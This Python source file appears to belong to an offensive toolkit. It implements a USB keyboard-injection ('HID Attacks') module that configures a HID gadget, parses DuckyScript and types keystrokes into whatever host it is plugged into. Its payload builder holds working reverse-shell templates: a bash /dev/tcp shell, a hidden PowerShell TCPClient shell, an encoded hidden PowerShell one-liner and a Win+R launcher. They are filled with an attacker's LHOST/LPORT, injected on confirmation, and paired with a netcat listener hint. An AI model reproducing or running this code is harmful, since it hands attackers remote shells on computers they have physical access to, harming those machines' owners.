import os
import time
import glob

from ..ui import render, menu
from ..ui.colors import *
from ..core.run import run
from ..core.errors import XiishError
from ..core.gadget import setup_hid_gadget, teardown_gadget, list_gadgets

from . import submenu

MOD_CTRL = 0x01
MOD_SHIFT = 0x02
MOD_ALT = 0x04
MOD_GUI = 0x08
MOD_RALT = 0x40

KEYS = {
    "ENTER": 0x28, "RETURN": 0x28, "ESC": 0x29, "ESCAPE": 0x29,
    "BACKSPACE": 0x2A, "TAB": 0x2B, "SPACE": 0x2C, "CAPSLOCK": 0x39,
    "PRINTSCREEN": 0x46, "SCROLLLOCK": 0x47, "PAUSE": 0x48,
    "INSERT": 0x49, "HOME": 0x4A, "PAGEUP": 0x4B, "DELETE": 0x4C,
    "END": 0x4D, "PAGEDOWN": 0x4E, "RIGHT": 0x4F, "LEFT": 0x50,
    "DOWN": 0x51, "UP": 0x52, "NUMLOCK": 0x53, "CLEAR": 0x4C,
    "DEL": 0x4C,
}

SHIFT_SYMBOLS = {
    "!": "1", "@": "2", "#": "3", "$": "4", "%": "5", "^": "6",
    "&": "7", "*": "8", "(": "9", ")": "0", "_": "-", "+": "=",
    "{": "[", "}": "]", "|": "\\", ":": ";", '"': "'", "<": ",",
    ">": ".", "?": "/", "~": "`",
}

PLAIN = {
    "-": 0x2D, "=": 0x2E, "[": 0x2F, "]": 0x30, "\\": 0x31,
    ";": 0x33, "'": 0x34, "`": 0x35, ",": 0x36, ".": 0x37, "/": 0x38,
    " ": 0x2C,
}

MODS = {"CTRL": MOD_CTRL, "SHIFT": MOD_SHIFT, "ALT": MOD_ALT,
        "GUI": MOD_GUI, "WINDOWS": MOD_GUI, "WIN": MOD_GUI, "RALT": MOD_RALT}


def _key_for_char(ch):
    if ch.isalpha():
        return (MOD_SHIFT if ch.isupper() else 0, ord(ch.lower()) - 0x61 + 0x04)
    if ch.isdigit():
        return (0, 0x27 if ch == "0" else ord(ch) - 0x31 + 0x1E)
    if ch in SHIFT_SYMBOLS:
        return (MOD_SHIFT, _key_for_char(SHIFT_SYMBOLS[ch])[1])
    if ch in PLAIN:
        return (0, PLAIN[ch])
    return (0, None)


def chars_to_events(text):
    events = []
    for ch in text:
        mod, kc = _key_for_char(ch)
        if kc is None:
            continue
        events.append((mod, kc))
    return events


def parse_ducky(text):
    steps = []  # (sleep_ms, [(mod, kc), ...])
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("REM") or line.startswith("#"):
            continue
        up = line.upper()
        toks = up.split()
        if up.startswith("STRING "):
            payload = line[len("STRING "):]
            out = []
            for ch in payload:
                if ch == "$":
                    steps.append((200, []))
                else:
                    out += chars_to_events(ch)
            if out:
                steps.append((0, out))
        elif up.startswith("DELAY "):
            try:
                steps.append((max(int(toks[1]), 1), []))
            except (ValueError, IndexError):
                pass
        elif up.startswith(("CTRL ", "ALT ", "SHIFT ", "GUI ", "WINDOWS ", "WIN ", "RALT ")):
            mod = 0
            i = 0
            rest = toks
            for t in toks:
                if t in MODS:
                    mod |= MODS[t]
                    i += 1
                else:
                    break
            keyname = " ".join(toks[i:]) if i < len(toks) else ""
            kc = _named_key(keyname)
            if kc:
                steps.append((0, [(mod, kc)]))
        else:
            kc = _named_key(up)
            if kc:
                steps.append((0, [(0, kc)]))
            else:
                steps.append((0, chars_to_events(line)))
    return steps


def _named_key(name):
    if name in KEYS:
        return KEYS[name]
    if len(name) == 1:
        return _key_for_char(name)[1]
    if name.startswith("F") and name[1:].isdigit():
        n = int(name[1:])
        if 1 <= n <= 12:
            return 0x3A + n - 1
    return None


def _frame(mod, kc):
    return bytes([mod, 0, kc, 0, 0, 0, 0, 0])


def send_keys(dev, steps, delay_ms=12):
    with open(dev, "wb") as f:
        for sleep_ms, evs in steps:
            if sleep_ms:
                time.sleep(sleep_ms / 1000.0)
            for mod, kc in evs:
                f.write(_frame(mod, kc))
                f.flush()
                time.sleep(delay_ms / 1000.0)
                f.write(bytes(8))
                f.flush()
                time.sleep(delay_ms / 1000.0)


def _find_hid_dev():
    for d in glob.glob("/dev/hidg*"):
        return d
    return None


def _require_dev(app):
    dev = _find_hid_dev()
    if dev:
        return dev
    render.warn("  no /dev/hidg* — attaching HID keyboard gadget now...")
    try:
        setup_hid_gadget()
    except XiishError as e:
        raise XiishError("HID gadget failed: " + str(e), hint=e.hint)
    dev = _find_hid_dev()
    if not dev:
        raise XiishError("HID device did not appear", hint="check USB mode: need OTG + device (gadget) role")
    return dev


def status(app):
    gadgets = list_gadgets()
    dev = _find_hid_dev()
    render.kv("HID status", [
        ("Gadgets", ", ".join(gadgets) or gray("none")),
        ("HID device", dev or gray("none")),
        ("USB role", "host" if os.path.exists("/sys/bus/usb") and not dev else ("gadget" if dev else "?")),
    ])
    if not dev:
        render.note("attach the keyboard gadget to use HID attacks (USB must be in OTG/gadget role)")
    render.pause()


def attach(app):
    try:
        setup_hid_gadget()
    except XiishError as e:
        raise XiishError(str(e), hint=e.hint)
    dev = _find_hid_dev()
    render.marker_ok(f"HID keyboard gadget attached → {orange(dev or 'no /dev/hidg* yet')}")
    render.pause()


def detach(app):
    teardown_gadget("hidg")
    render.marker_ok("HID gadget removed")
    render.pause()


def type_test(app):
    dev = _require_dev(app)
    t = menu.ask("Text to type (empty = back)", default="Hello from xiish HID")
    if not t:
        return
    steps = [(0, chars_to_events(t))]
    render.note(f"typing {len(t)} chars to {orange(dev)}...")
    send_keys(dev, steps)
    render.marker_ok("sent")
    render.pause()


def _pick_ducky(app):
    files = sorted(glob.glob(os.path.join(app.config.sessions_dir(), "*.duck")), reverse=True)
    items = [(os.path.basename(f), "") for f in files]
    items.append(("custom path...", ""))
    res = menu.select("DuckyScript file", items, color=ORANGE)
    if res[0] != "select":
        return None
    if res[1] == len(files):
        p = menu.ask("Path to .duck file", default="")
        return p if os.path.exists(p or "") else None
    return files[res[1]]


def run_ducky(app):
    dev = _require_dev(app)
    p = _pick_ducky(app)
    if not p:
        render.warn("  file not found")
        render.pause()
        return
    with open(p, encoding="utf-8", errors="replace") as f:
        text = f.read()
    steps = parse_ducky(text)
    render.note(f"parsed {len(steps)} steps from {orange(p)} — injecting to {orange(dev)}")
    render.warn("  device will receive keystrokes NOW")
    if not menu.confirm("Inject?", default_no=False):
        return
    send_keys(dev, steps)
    render.marker_ok("injection complete")
    render.pause()


PAYLOADS = {
    "bash reverse shell": {
        "ext": "sh",
        "template": "STRING bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\nENTER",
    },
    "powershell reverse shell": {
        "ext": "ps1",
        "template": "STRING powershell -nop -w hidden -c \"$c=New-Object Net.Sockets.TCPClient('{LHOST}',{LPORT});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(($r+TEXT({LHOST} ':' {LPORT})+'PS> ')|ForEach{{$_.ToCharArray()}},0,$r.Length*2)}}\"\nENTER",
    },
    "cmd.exe powershell one-liner": {
        "ext": "cmd",
        "template": "STRING powershell -w hidden -enc {ENC}\nENTER",
    },
    "windows run dialog (Win+R)": {
        "ext": "win",
        "template": "GUI r\nDELAY 400\nSTRING powershell -w hidden {CMD}\nENTER",
    },
}


def builder(app):
    items = [(name, "") for name in PAYLOADS]
    res = menu.select("Payload template", items, color=MAGENTA)
    if res[0] != "select":
        return
    name = items[res[1]][0]
    tpl = PAYLOADS[name]
    lhost = menu.ask("LHOST", default="")
    if not lhost:
        return
    lport = menu.ask("LPORT", default="4444")
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    path = os.path.join(app.config.sessions_dir(), f"ducky-{name.replace(' ', '-')}-{int(time.time())}.duck")
    body = tpl["template"].format(LHOST=lhost, LPORT=lport, CMD="", ENC="")
    with open(path, "w") as f:
        f.write(f"REM xiish payload: {name}\nREM LHOST={lhost} LPORT={lport}\n" + body)
    render.marker_ok(f"payload written → {orange(path)}")
    render.note("pair with a listener: nc -lvnp " + lport)
    if menu.confirm("Inject this payload now?", default_no=False):
        dev = _require_dev(app)
        steps = parse_ducky(open(path).read())
        send_keys(dev, steps)
        render.marker_ok("injected")
    render.pause()


def entry(app):
    return submenu(app, "HID Attacks", [
        ("Status", "gadget, /dev/hidg0, usb role", status),
        ("Attach HID keyboard gadget", "configfs setup", attach),
        ("Detach gadget", "teardown configfs", detach),
        ("Type text", "test keystroke channel", type_test),
        ("Run DuckyScript", "file picker → parse → inject", run_ducky),
        ("Payload builder", "reverse-shell templates with LHOST/LPORT", builder),
    ], color=ORANGE)


ACTIONS = {
    "status": (status, "hid status"),
    "attach": (attach, "attach keyboard gadget"),
    "detach": (detach, "detach gadget"),
    "type": (type_test, "type text"),
    "ducky": (run_ducky, "run duckyscript"),
    "builder": (builder, "payload builder"),
}
